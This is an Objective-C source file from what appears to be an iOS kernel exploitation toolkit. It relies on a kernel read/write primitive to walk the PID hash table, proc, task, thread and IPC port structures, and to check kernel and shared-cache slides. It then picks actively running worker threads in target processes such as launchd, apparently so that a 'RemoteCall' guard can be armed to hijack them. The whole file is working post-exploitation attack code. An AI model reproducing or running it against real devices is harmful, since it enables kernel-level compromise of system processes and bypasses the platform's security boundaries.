#import "demo_target.h"

#import "krw.h"
#import "krw_private.h"
#import "krw_util.h"

#import <dlfcn.h>
#import <mach-o/dyld.h>
#import <mach/mach.h>
#import <string.h>
#import <unistd.h>

extern int proc_listpids(uint32_t type, uint32_t typeInfo, void* buffer, int bufferSize);
extern int proc_name(int pid, void* buffer, uint32_t bufferSize);

enum {
    RCProcAllPIDs = 1,
};

static RCDemoLayout gLayout;
static BOOL gLayoutReady;

static BOOL RCFail(NSString** error, NSString* message) {
    if (error) *error = message;
    return NO;
}

static BOOL RCRead(uint64_t address, void* output, size_t size) {
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static BOOL RCKernelPointer(uint64_t value, uint32_t bits) {
    uint64_t canonical = krw_canonical_pointer(value, bits);
    if (bits == 39) {
        uint64_t top = canonical >> 32;
        return canonical != 0 && top >= UINT64_C(0xffffffc0) && top <= UINT64_C(0xfffffff0);
    }
    uint64_t top = canonical >> 32;
    return canonical != 0 && top >= UINT64_C(0xfffffc00) && top <= UINT64_C(0xfffffeff);
}

static BOOL RCReadPointer(uint64_t address, uint32_t bits, uint64_t* value) {
    uint64_t raw = 0;
    if (!RCRead(address, &raw, sizeof(raw))) return NO;
    uint64_t resolved = krw_access_pointer(raw, bits);
    if (!RCKernelPointer(resolved, bits)) return NO;
    *value = resolved;
    return YES;
}

uint64_t RCDemoPointerForAccess(uint64_t raw) {
    return gLayoutReady ? krw_access_pointer(raw, gLayout.kernel_va_bits) : 0;
}

BOOL RCDemoKernelPointer(uint64_t value) {
    return gLayoutReady && RCKernelPointer(value, gLayout.kernel_va_bits);
}

BOOL RCDemoReadPointer(uint64_t address, uint64_t* value) {
    return gLayoutReady && value && RCReadPointer(address, gLayout.kernel_va_bits, value);
}

static uint64_t RCDecodeSMRPointer(uint64_t raw, uint32_t bits) {
    if (bits == 39) {
        uint64_t value = krw_canonical_pointer(raw, bits);
        const uint64_t smrBit = UINT64_C(2) << 37;
        const uint64_t compact = UINT64_C(0xffffffffffffc000) & ~smrBit;
        const uint64_t pointer = UINT64_C(0xffffffffffffffe0) & ~smrBit;
        if ((value & smrBit) == 0) {
            if (value) value = (value & compact) | smrBit;
        } else {
            value = (value & pointer) | smrBit;
        }
        return krw_canonical_pointer(value, bits);
    }
    const uint64_t mask = (UINT64_C(1) << 42) - 1;
    const uint64_t sign = UINT64_C(1) << 41;
    uint64_t value = raw & mask;
    if ((value & sign) == 0) {
        if (!value) return 0;
        value = (value & ~UINT64_C(0x3fff) & ~sign) | sign;
    } else {
        value &= ~UINT64_C(0x1f);
    }
    uint64_t canonical = krw_canonical_pointer(value, bits);
    const uint64_t tagMask = UINT64_C(0x0f00000000000000);
    return (canonical & ~tagMask) | (raw & tagMask);
}

static BOOL RCResolveProc(const RCDemoLayout* layout, pid_t wanted, uint64_t* proc) {
    uint64_t descriptor = 0;
    if (!layout || !proc || !RCRead(layout->pid_hash_descriptor, &descriptor, sizeof(descriptor))) return NO;
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    uint64_t mask = shift < 64 ? UINT64_MAX >> shift : 0;
    uint64_t table = krw_access_pointer(descriptor, layout->kernel_va_bits);
    if (shift < 32 || mask < 7 || mask > UINT16_MAX || (mask & (mask + 1)) || !RCKernelPointer(table, layout->kernel_va_bits)) return NO;
    uint64_t index = krw_pid_hash((uint32_t)wanted) & mask;
    uint64_t rawLink = 0;
    if (!RCRead(table + index * sizeof(uint64_t), &rawLink, sizeof(rawLink))) return NO;
    for (unsigned chain = 0; chain < 24 && rawLink; ++chain) {
        uint64_t link = krw_access_pointer(rawLink, layout->kernel_va_bits);
        if (!RCKernelPointer(link, layout->kernel_va_bits) || link < RCProcPIDHashLinkOffset) break;
        uint64_t candidate = link - RCProcPIDHashLinkOffset;
        uint32_t pid = UINT32_MAX;
        if (!RCRead(candidate + RCProcPIDOffset, &pid, sizeof(pid))) return NO;
        if (pid == (uint32_t)wanted) {
            *proc = candidate;
            return YES;
        }
        if (!RCRead(link, &rawLink, sizeof(rawLink))) return NO;
    }
    return NO;
}

static BOOL RCProcNameMatches(const RCDemoLayout* layout, uint64_t proc, const char* wanted) {
    size_t length = wanted ? strlen(wanted) : 0;
    char observed[32] = {0};
    return length > 0 && length < sizeof(observed) && RCKernelPointer(proc, layout->kernel_va_bits) && RCRead(proc + layout->proc_name, observed, length + 1) &&
           memcmp(observed, wanted, length + 1) == 0;
}
static BOOL RCResolveTask(const RCDemoLayout* layout, uint64_t proc, uint64_t* taskOut, uint64_t* threadOut, uint64_t* troOut, uint32_t* ctidOut) {
    uint64_t procRO = 0, task = 0, thread = 0, tro = 0;
    uint64_t owner = 0, ownerProc = 0, ownerTask = 0, predecessor = 0;
    uint32_t ctid = 0;
    if (!layout || !taskOut || !RCKernelPointer(proc, layout->kernel_va_bits) || !RCReadPointer(proc + RCProcROOffset, layout->kernel_va_bits, &procRO) ||
        !RCReadPointer(procRO + RCProcROTaskOffset, layout->kernel_va_bits, &task) || !RCReadPointer(task + RCTaskThreadsOffset, layout->kernel_va_bits, &thread) ||
        !RCReadPointer(thread + layout->thread_t_tro, layout->kernel_va_bits, &tro) || !RCReadPointer(tro + RCThreadROOwnerOffset, layout->kernel_va_bits, &owner) ||
        !RCReadPointer(tro + RCThreadROProcOffset, layout->kernel_va_bits, &ownerProc) || !RCReadPointer(tro + RCThreadROTaskOffset, layout->kernel_va_bits, &ownerTask) ||
        !RCReadPointer(thread + layout->thread_task_threads + 8, layout->kernel_va_bits, &predecessor) || !RCRead(thread + layout->thread_ctid, &ctid, sizeof(ctid)) || owner != thread ||
        ownerProc != proc || ownerTask != task || predecessor != task + RCTaskThreadsOffset || ctid == 0)
        return NO;
    *taskOut = task;
    if (threadOut) *threadOut = thread;
    if (troOut) *troOut = tro;
    if (ctidOut) *ctidOut = ctid;
    return YES;
}

static BOOL RCValidateThreadForTask(const RCDemoLayout* layout, uint64_t proc, uint64_t task, uint64_t thread, uint64_t* troOut, uint32_t* ctidOut) {
    uint64_t tro = 0, owner = 0, ownerProc = 0, ownerTask = 0, options = 0, astWord = 0;
    uint32_t ctid = 0;
    if (!layout || !RCKernelPointer(thread, layout->kernel_va_bits)) return NO;
    if (!RCReadPointer(thread + layout->thread_t_tro, layout->kernel_va_bits, &tro) || !RCReadPointer(tro + RCThreadROOwnerOffset, layout->kernel_va_bits, &owner) ||
        !RCReadPointer(tro + RCThreadROProcOffset, layout->kernel_va_bits, &ownerProc) || !RCReadPointer(tro + RCThreadROTaskOffset, layout->kernel_va_bits, &ownerTask) ||
        !RCRead(thread + layout->thread_ctid, &ctid, sizeof(ctid)) || !RCRead(thread + RCThreadOptionsOffset, &options, sizeof(options)))
        return NO;
    if (owner != thread || ownerProc != proc || ownerTask != task || ctid == 0) return NO;
    if (options & 0x8000ULL) return NO; // TH_IN_MACH_EXCEPTION
    uint64_t astAddress = thread + (layout->thread_ast & ~7U);
    if (RCRead(astAddress, &astWord, sizeof(astWord))) {
        unsigned shift = (layout->thread_ast & 7U) * 8U;
        if (((astWord >> shift) & 0xffffffffULL) & 0x1000ULL) return NO; // AST_GUARD already armed
    }
    if (troOut) *troOut = tro;
    if (ctidOut) *ctidOut = ctid;
    return YES;
}

BOOL RCDemoResolveWorkerThreadForProc(uint64_t proc, uint64_t* taskOut, uint64_t* threadOut, uint64_t* threadROOut, uint32_t* ctidOut, uint32_t* threadCountOut) {
    if (!gLayoutReady || !taskOut || !threadOut || !threadROOut || !ctidOut || !RCKernelPointer(proc, gLayout.kernel_va_bits)) return NO;
    uint32_t bits = gLayout.kernel_va_bits;
    uint64_t procRO = 0, task = 0, head = 0, cur = 0;
    if (!RCReadPointer(proc + RCProcROOffset, bits, &procRO) || !RCReadPointer(procRO + RCProcROTaskOffset, bits, &task) || !RCKernelPointer(task, bits)) return NO;
    head = task + RCTaskThreadsOffset;
    if (!RCReadPointer(head, bits, &cur)) return NO;
    enum { RCWorkerMaxCandidates = 48 };
    struct { uint64_t thread, tro; uint32_t ctid; int rawIndex, activeHits, kstackOk; } candidates[RCWorkerMaxCandidates];
    int candidateCount = 0, validCount = 0;
    for (unsigned rawIndex = 0; cur && cur != head && rawIndex < 2048; ++rawIndex) {
        uint64_t tro = 0, kstack = 0;
        uint32_t ctid = 0;
        if (RCValidateThreadForTask(&gLayout, proc, task, cur, &tro, &ctid)) {
            validCount++;
            if (candidateCount < RCWorkerMaxCandidates) {
                int kstackOk = RCReadPointer(cur + RCThreadKernelStackOffset, bits, &kstack) ? 1 : 0;
                candidates[candidateCount].thread = cur;
                candidates[candidateCount].tro = tro;
                candidates[candidateCount].ctid = ctid;
                candidates[candidateCount].rawIndex = (int)rawIndex;
                candidates[candidateCount].activeHits = 0;
                candidates[candidateCount].kstackOk = kstackOk;
                candidateCount++;
            }
        }
        uint64_t next = 0;
        if (!RCReadPointer(cur + gLayout.thread_task_threads, bits, &next) || next == cur) break;
        cur = next;
    }
    if (validCount == 0) return NO;
    /* Launchd/dtappserviced worker threads are preferred over thread 0 (main).
     * Sample the per-CPU active thread pointer for a few milliseconds so we
     * pick one that is actually running when the guard is armed. */
    for (int round = 0; round < 5; ++round) {
        for (int i = 0; i < candidateCount; ++i) {
            uint64_t cpu = 0, active = 0;
            if (RCReadPointer(candidates[i].thread + 0x1b8, bits, &cpu) && RCReadPointer(cpu + 0x30, bits, &active) &&
                krw_canonical_pointer(active, bits) == krw_canonical_pointer(candidates[i].thread, bits))
                candidates[i].activeHits++;
        }
        usleep(1000);
    }
    int firstAny = -1, firstWorker = -1, bestActiveWorker = -1, bestActiveScore = -1;
    for (int i = 0; i < candidateCount; ++i) {
        if (firstAny < 0) firstAny = i;
        if (candidates[i].rawIndex > 0 && firstWorker < 0) firstWorker = i;
        if (candidates[i].rawIndex > 0 && candidates[i].activeHits > 0) {
            int score = candidates[i].activeHits * 100 + candidates[i].kstackOk * 10;
            if (score > bestActiveScore) {
                bestActiveScore = score;
                bestActiveWorker = i;
            }
        }
    }
    int chosen = bestActiveWorker >= 0 ? bestActiveWorker : (firstWorker >= 0 ? firstWorker : firstAny);
    *taskOut = task;
    *threadOut = candidates[chosen].thread;
    *threadROOut = candidates[chosen].tro;
    *ctidOut = candidates[chosen].ctid;
    if (threadCountOut) *threadCountOut = (uint32_t)validCount;
    return YES;
}

static BOOL RCResolvePortKobject(const RCDemoLayout* layout, uint64_t task, mach_port_t name, uint64_t* object) {
    uint64_t space = 0;
    uint64_t rawTable = 0;
    uint64_t port = 0;
    if (!layout || !object || !RCKernelPointer(task, layout->kernel_va_bits) || !RCReadPointer(task + RCTaskItkSpaceOffset, layout->kernel_va_bits, &space) ||
        !RCRead(space + RCIPCSpaceTableOffset, &rawTable, sizeof(rawTable)))
        return NO;
    uint64_t table = RCDecodeSMRPointer(rawTable, layout->kernel_va_bits);
    uint64_t entry = table + ((uint64_t)(uint32_t)name >> 8) * RCIPCEntrySize;
    if (!RCKernelPointer(table, layout->kernel_va_bits) || !RCReadPointer(entry + RCIPCEntryObjectOffset, layout->kernel_va_bits, &port) ||
        !RCReadPointer(port + RCIPCPortKobjectOffset, layout->kernel_va_bits, object))
        return NO;
    return YES;
}

static BOOL RCResolveIPC(RCDemoLayout* layout) {
    uint64_t object = 0;
    return RCResolvePortKobject(layout, layout->self_task, mach_task_self(), &object) && object == layout->self_task;
}

static BOOL RCDyldSharedCacheSlide(uint32_t* slide) {
    Dl_info info = {0};
    void* symbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!symbol || dladdr(symbol, &info) == 0 || !info.dli_fbase) return NO;
    for (uint32_t index = 0; index < _dyld_image_count(); ++index) {
        if (_dyld_get_image_header(index) != info.dli_fbase) continue;
        intptr_t value = _dyld_get_image_vmaddr_slide(index);
        if (value < 0 || (uint64_t)value > UINT32_MAX) return NO;
        *slide = (uint32_t)value;
        return YES;
    }
    return NO;
}

static BOOL RCResolveSharedCacheSlide(RCDemoLayout* layout) {
    uint32_t liveSlide = 0;
    uint32_t kernelSlide = 0;
    if (!layout->task_shared_region_slide || !RCDyldSharedCacheSlide(&liveSlide) || liveSlide == 0 || !RCRead(layout->self_task + layout->task_shared_region_slide, &kernelSlide, sizeof(kernelSlide)))
        return NO;
    return kernelSlide == liveSlide;
}

BOOL RCDemoResolveTarget(NSString** error) {
    RCDemoLayout layout = {0};
    KRWKernelLayout kernel = {0};
    KRWInfo info = krw_info();
    if (!info.kernelBase || krw_resolved_layout(&kernel) != KRWStatusOK ||
        __builtin_add_overflow(kernel.socketPIDHashDescriptor, info.kernelSlide, &layout.pid_hash_descriptor) ||
        __builtin_add_overflow(kernel.remoteCallTROLockReturn, info.kernelSlide, &layout.tro_lock_return)) {
        return RCFail(error, @"KRW has no resolved process or RemoteCall code layout");
    }
    layout.tro_spill_from_fp = (int32_t)kernel.remoteCallTROSpillFromFP;
    layout.thread_mutex_lck_mtx_data = kernel.remoteCallThreadMutexOffset;
    layout.thread_ctid = kernel.remoteCallThreadCtidOffset;
    layout.thread_ast = kernel.remoteCallThreadASTOffset;
    layout.task_exc_guard = kernel.remoteCallTaskExcGuardOffset;
    layout.task_shared_region_slide = kernel.remoteCallTaskSharedRegionSlideOffset;
    layout.exception_action_size = kernel.remoteCallExceptionActionSize;
    layout.kernel_va_bits = (info.kernelBase >> 40) == 0xffffff ? 39 : 42;
    layout.proc_name = layout.kernel_va_bits == 42 ? 0x56d : 0x55c;
    if (layout.thread_mutex_lck_mtx_data < 0x88) {
        return RCFail(error, @"RemoteCall thread offsets are invalid");
    }
    layout.thread_t_tro = layout.thread_mutex_lck_mtx_data - 0x28;
    layout.thread_task_threads = layout.thread_t_tro - 0x10;
    layout.thread_mach_exc_os_reason = layout.thread_task_threads - 0x50;
    layout.thread_mach_exc_code = layout.thread_mach_exc_os_reason + 8;
    layout.thread_mach_exc_subcode = layout.thread_mach_exc_os_reason + 0x10;
    uint64_t selfProc = 0;
    if (!RCResolveProc(&layout, getpid(), &selfProc) || !RCResolveTask(&layout, selfProc, &layout.self_task, NULL, NULL, NULL) || !RCResolveIPC(&layout) ||
        (layout.kernel_va_bits == 42 && !RCResolveSharedCacheSlide(&layout))) {
        memset(&gLayout, 0, sizeof(gLayout));
        gLayoutReady = NO;
        return RCFail(error, @"live kernel object validation failed");
    }
    gLayout = layout;
    gLayoutReady = YES;
    return YES;
}

const RCDemoLayout* RCDemoCurrentLayout(void) {
    return gLayoutReady ? &gLayout : NULL;
}

BOOL RCDemoResolveProcByPID(pid_t pid, uint64_t* proc) {
    return gLayoutReady && pid > 0 && proc && RCResolveProc(&gLayout, pid, proc);
}

BOOL RCDemoResolveTaskForProc(uint64_t proc, uint64_t* task, uint64_t* thread, uint64_t* threadRO, uint32_t* ctid) {
    return gLayoutReady && RCResolveTask(&gLayout, proc, task, thread, threadRO, ctid);
}

BOOL RCDemoResolvePortKobject(uint64_t task, mach_port_t port, uint64_t* object) {
    return gLayoutReady && MACH_PORT_VALID(port) && RCResolvePortKobject(&gLayout, task, port, object);
}

static BOOL RCPIDNameMatches(pid_t pid, const char* name) {
    char processName[64] = {0};
    if (proc_name(pid, processName, sizeof(processName)) > 0 && strcmp(processName, name) == 0) {
        return YES;
    }
    uint64_t proc = 0;
    return gLayoutReady && RCResolveProc(&gLayout, pid, &proc) && RCProcNameMatches(&gLayout, proc, name);
}

pid_t RCDemoPIDForName(const char* name) {
    if (!name || !*name) return -1;
    int bytes = proc_listpids(RCProcAllPIDs, 0, NULL, 0);
    if (bytes > 0) {
        NSMutableData* storage = [NSMutableData dataWithLength:(NSUInteger)bytes];
        bytes = proc_listpids(RCProcAllPIDs, 0, storage.mutableBytes, bytes);
        if (bytes > 0) {
            pid_t* pids = storage.mutableBytes;
            size_t count = (size_t)bytes / sizeof(*pids);
            for (size_t index = 0; index < count; ++index) {
                if (pids[index] < 1) continue;
                if (RCPIDNameMatches(pids[index], name)) {
                    return pids[index];
                }
            }
        }
    }
    // SpringBoard/launchd normally have low PIDs after boot. If libproc omitted them,
    // probe only this bounded range through the exact PID hash.
    if (gLayoutReady) {
        for (pid_t pid = 1; pid <= 4096; ++pid) {
            if (!RCPIDNameMatches(pid, name)) continue;
            return pid;
        }
    }
    return -1;
}
